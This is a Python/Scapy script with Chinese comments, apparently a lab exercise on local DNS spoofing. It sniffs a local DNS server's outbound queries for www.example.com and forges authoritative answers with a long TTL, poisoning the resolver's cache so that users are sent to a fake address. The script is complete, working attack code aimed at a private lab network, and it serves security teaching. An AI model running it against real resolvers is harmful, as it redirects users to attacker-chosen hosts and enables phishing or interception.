#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Lab13 - 本地 DNS 欺骗 Task 2：缓存投毒（伪造 Answer 段）
--------------------------------------------------------
工作原理：
  本地 DNS(10.9.0.53) 缓存里没有 www.example.com 时，会替用户去问
  example.com 的权威服务器（源端口固定 33333）。
  攻击机嗅到这个"出站查询"，立刻伪造权威服务器的应答回给 10.9.0.53。
  DNS 服务器接受后会把结果写进缓存（TTL 259200 秒），
  之后所有用户查询都得到假地址 —— 一次投毒，长期有效。
运行：sudo python3 spoof_dns_task2.py
"""
from scapy.all import *

IFACE   = "br-xxxxxxxxxxxx"   # 10.9.0.0/24 网桥接口名（用 ip -br addr 查）
FAKE_IP = "1.2.3.4"


def spoof_dns(pkt):
    # pkt 是 10.9.0.53:33333 -> 权威服务器:53 的出站查询
    if DNS in pkt and pkt[DNS].qd is not None \
            and b"www.example.com" in pkt[DNS].qd.qname:
        print("[+] 嗅到 DNS 服务器出站查询: id=%d  %s:%d -> %s:%d"
              % (pkt[DNS].id, pkt[IP].src, pkt[UDP].sport,
                 pkt[IP].dst, pkt[UDP].dport))

        # 冒充权威服务器（源 = 权威服务器 IP，目的 = 本地 DNS）
        ip  = IP(src=pkt[IP].dst, dst=pkt[IP].src)
        udp = UDP(sport=53, dport=pkt[UDP].sport)   # dport 会是 33333

        ans = DNSRR(rrname=pkt[DNS].qd.qname, type="A",
                    ttl=259200, rdata=FAKE_IP)

        dns = DNS(id=pkt[DNS].id, aa=1, rd=0, qr=1,
                  qdcount=1, ancount=1, nscount=0, arcount=0,
                  qd=pkt[DNS].qd, an=ans)

        send(ip / udp / dns, verbose=0)
        print("[+] 已投毒: %s -> %s" % (pkt[DNS].qd.qname.decode(), FAKE_IP))


# 只嗅探本地 DNS 服务器向外发出的查询
sniff(iface=IFACE,
      filter="udp and src host 10.9.0.53 and dst port 53",
      prn=spoof_dns)
